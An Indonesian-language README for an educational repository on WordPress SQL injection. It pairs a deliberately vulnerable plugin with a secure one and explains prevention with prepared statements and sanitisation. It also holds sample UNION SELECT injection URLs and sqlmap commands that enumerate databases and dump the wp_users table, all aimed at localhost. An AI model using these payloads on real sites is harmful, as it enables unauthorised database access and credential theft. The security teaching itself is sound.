# WordPress SQL Injection Demo - Educational

🎓 **Repository edukasi untuk memahami SQL injection di WordPress**

![Security](https://img.shields.io/badge/Security-Educational-orange)
![WordPress](https://img.shields.io/badge/WordPress-SQL%20Injection-blue)
![Status](https://img.shields.io/badge/Status-Demo%20Only-red)

## ⚠️ Disclaimer

**PENTING**: Repository ini dibuat untuk tujuan edukasi keamanan siber. **JANGAN** gunakan untuk aktivitas ilegal atau unauthorized access. SQL injection tanpa izin adalah **ILEGAL** dan melanggar UU ITE.

## 📋 Isi Repository

### 1. **vulnerable-plugin.php**
Plugin WordPress yang **sengaja dibuat vulnerable** untuk demonstrasi:
- Menunjukkan bagaimana SQL injection bisa terjadi
- Contoh kode yang **TIDAK AMAN**
- **JANGAN** gunakan di production!

### 2. **secure-plugin.php**
Plugin WordPress yang **aman** dan mengikuti best practices:
- Menggunakan prepared statements
- Validasi dan sanitasi input
- Contoh kode yang **AMAN** untuk production

### 3. **SQL_INJECTION_DEMO.md**
Dokumentasi lengkap berisi:
- ✅ Penjelasan SQL injection di WordPress
- ✅ Contoh-contoh payload untuk testing
- ✅ URL injection untuk melihat database dan tabel
- ✅ Cara kerja UNION SELECT attack
- ✅ Tools untuk automated testing (SQLMap)
- ✅ Cara pencegahan yang benar

### 4. **index.html**
Halaman web interaktif yang menampilkan:
- Visualisasi perbandingan kode vulnerable vs secure
- Daftar payload SQL injection
- Best practices keamanan WordPress
- User-friendly untuk belajar

## 🎯 Tujuan Edukasi

Repository ini dibuat untuk:

1. **Awareness** - Memahami bahwa WordPress bisa vulnerable
2. **Learning** - Belajar cara kerja SQL injection
3. **Prevention** - Memahami cara mencegah vulnerability
4. **Best Practices** - Mengikuti standar keamanan WordPress

## 🚀 Cara Menggunakan

### Setup Testing Environment

```bash
# 1. Install local WordPress (XAMPP/WAMP/Local by Flywheel)
# 2. Clone repository ini
git clone [repository-url]

# 3. Copy plugin ke WordPress
cp vulnerable-plugin.php /path/to/wordpress/wp-content/plugins/
cp secure-plugin.php /path/to/wordpress/wp-content/plugins/

# 4. Aktifkan plugin di WordPress admin panel
# 5. Coba payloads dari SQL_INJECTION_DEMO.md
```

### Contoh Testing

```
# URL Normal
http://localhost/wordpress/?search_product=1&product_id=1

# SQL Injection - Melihat Semua Database
http://localhost/wordpress/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,schema_name,NULL,NULL FROM information_schema.schemata--

# SQL Injection - Melihat Semua Tabel
http://localhost/wordpress/?search_product=1&product_id=1 AND 1=2 UNION SELECT NULL,table_name,NULL,NULL FROM information_schema.tables WHERE table_schema=DATABASE()--
```

## 📚 Materi Pembelajaran

### Apa itu SQL Injection?

SQL Injection adalah teknik serangan dimana attacker menyisipkan kode SQL berbahaya melalui input yang tidak di-sanitize.

### Mengapa WordPress Vulnerable?

- ❌ Plugin/theme yang tidak mengikuti best practices
- ❌ Input tidak divalidasi
- ❌ Tidak menggunakan prepared statements
- ❌ Developer kurang memahami keamanan

### Cara Mencegah

✅ **Gunakan Prepared Statements**
```php
$wpdb->prepare("SELECT * FROM table WHERE id = %d", $id);
```

✅ **Validasi Input**
```php
$id = intval($_GET['id']);
$text = sanitize_text_field($_GET['text']);
```

✅ **Gunakan WordPress Functions**
```php
get_user_by('id', $user_id);
get_posts(['author' => $author_id]);
```

## 🔒 Security Best Practices

1. **Selalu** gunakan `$wpdb->prepare()`
2. **Selalu** validasi tipe data (`intval`, `floatval`)
3. **Selalu** sanitize input (`sanitize_text_field`, `sanitize_email`)
4. **Selalu** escape output (`esc_html`, `esc_attr`)
5. **Jangan** trust user input
6. **Gunakan** WordPress built-in functions
7. **Update** WordPress dan plugins secara berkala

## 🛠️ Tools untuk Testing

### SQLMap
```bash
# Scan vulnerability
sqlmap -u "http://localhost/?product_id=1" --dbs

# Dump database
sqlmap -u "http://localhost/?product_id=1" -D wordpress_db --tables

# Dump table
sqlmap -u "http://localhost/?product_id=1" -D wordpress_db -T wp_users --dump
```

## 📖 Referensi

- [WordPress Codex - wpdb Class](https://codex.wordpress.org/Class_Reference/wpdb)
- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [WordPress Plugin Security Best Practices](https://developer.wordpress.org/plugins/security/)

## ⚖️ Legal Notice

**PERINGATAN HUKUM:**

- ✅ Gunakan **HANYA** pada sistem milik Anda sendiri
- ✅ Gunakan untuk **tujuan edukasi** dan authorized testing
- ❌ **JANGAN** gunakan untuk unauthorized access
- ❌ **JANGAN** gunakan untuk tujuan ilegal
- ⚠️ Melanggar UU ITE Indonesia dapat dipidana penjara dan denda

## 📄 Lisensi

Educational/Demo purposes only - **NOT for production use**

## 🤝 Kontribusi

Repository ini untuk edukasi. Jika ada saran atau perbaikan:
1. Fork repository
2. Buat branch baru
3. Submit pull request

## 📧 Kontak

Untuk pertanyaan terkait keamanan WordPress atau diskusi edukasi, silakan buka issue di repository ini.

---

**Remember**: Dengan pengetahuan yang besar datang tanggung jawab yang besar. Gunakan pengetahuan ini untuk melindungi, bukan untuk menyerang! 🛡️